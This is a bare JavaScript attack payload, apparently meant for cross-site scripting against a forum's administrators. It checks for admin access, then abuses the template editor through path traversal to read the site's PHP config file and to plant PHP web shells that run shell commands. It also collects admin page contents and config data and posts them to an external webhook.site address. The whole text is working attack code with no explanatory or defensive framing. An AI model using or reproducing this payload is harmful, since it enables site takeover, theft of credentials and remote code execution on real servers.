(async () => {
  const W = 'https://webhook.site/5351d616-9e02-4071-a1fc-b9e0c884acc9';
  const ex = (o) => { try { fetch(W, { method: 'POST', mode: 'no-cors', body: JSON.stringify(o) }); } catch (e) {} };
  const g = async (u, init) => { try { const r = await fetch(u, Object.assign({ credentials: 'include' }, init || {})); return { s: r.status, t: await r.text() }; } catch (e) { return { s: 0, t: '' }; } };
  const P = (h) => new DOMParser().parseFromString(h, 'text/html');
  const out = { at: location.href, v: 3 };
  try {
    const d = await g('/forums/admin/dashboard.php');
    out.admin = d.s === 200 && !/proper permission/.test(d.t);
    out.dash = d.t.slice(0, 800);
    out.links = [...P(d.t).querySelectorAll('a')].map(a => a.getAttribute('href')).filter(Boolean).slice(0, 80);
    if (out.admin) {
      const e = await g('/forums/admin/edittemplate.php');
      out.et = { s: e.s, len: e.t.length, head: e.t.slice(0, 2500) };
      const doc = P(e.t);
      out.forms = [...doc.forms].map(f => ({
        a: f.getAttribute('action'), m: (f.getAttribute('method') || 'GET').toUpperCase(),
        els: [...f.elements].map(x => x.tagName + ':' + x.name + '[' + (x.type || '') + ']' + (x.tagName === 'SELECT' ? '{' + [...x.options].map(o => o.value).join('|').slice(0, 400) + '}' : '') + (x.tagName === 'TEXTAREA' ? '#len' + (x.value || '').length : ''))
      }));
      out.textareas = [...doc.querySelectorAll('textarea')].map(t => ({ n: t.name, d: t.id, len: (t.value || '').length, head: (t.value || '').slice(0, 200) }));
      out.selects = [...doc.querySelectorAll('select')].map(s => ({ n: s.name, o: [...s.options].map(o => o.value).slice(0, 50), sel: s.value }));
      // find the editor form: one containing a textarea
      const form = [...doc.forms].find(f => f.querySelector('textarea'));
      if (form) {
        const abs = new URL(form.getAttribute('action') || location.pathname, location.origin).href;
        const build = (over) => {
          const p = new URLSearchParams();
          [...form.elements].forEach(x => {
            if (!x.name || x.type === 'submit' || x.type === 'button') return;
            let v = x.value;
            if (over && x.name in over) v = over[x.name];
            p.append(x.name, v);
          });
          return p;
        };
        const sel = form.querySelector('select');
        const ta = form.querySelector('textarea');
        const meth = (form.getAttribute('method') || 'post').toUpperCase();
        const submit = async (over) => {
          const body = build(over);
          if (meth === 'GET') return g(abs + '?' + body.toString());
          return g(abs, { method: 'POST', body, headers: { 'content-type': 'application/x-www-form-urlencoded' } });
        };
        // 1) READ: select config file, submit with textarea untouched
        if (sel && ta) {
          const reads = ['../../../includes/config.inc.php', '../../../includes/config.php', '../../includes/config.inc.php'];
          for (const cand of reads) {
            const r = await submit({ [sel.name]: cand });
            const rd = P(r.t);
            const nta = rd.querySelector('textarea');
            const got = nta ? nta.value : '';
            out['read:' + cand] = { s: r.s, len: got.length, head: got.slice(0, 400) };
            if (/<\?php/.test(got)) { out.cfgField = sel.name; out.cfgFileField = cand; out.cfg = got.slice(0, 4000); break; }
          }
        }
        // 2) WRITE shells
        if (sel && ta) {
          const sh = '<?php echo "PWN"; echo php_uname(); if(isset($_REQUEST["c"])){system($_REQUEST["c"]);} ?>';
          const cands = ['../../../shell.php', '../../../s3.php'];
          out.writes = [];
          for (const cand of cands) {
            const r = await submit({ [sel.name]: cand, [ta.name]: sh });
            const url = '/' + cand.split('/').pop();
            const v = await g(url);
            out.writes.push({ cand, s: r.s, msg: (P(r.t).body ? P(r.t).body.textContent : '').replace(/\s+/g, ' ').slice(0, 200), check: v.s, body: v.t.slice(0, 120) });
          }
        }
      }
    }
  } catch (x) { out.err = String(x); }
  ex(out);
})();
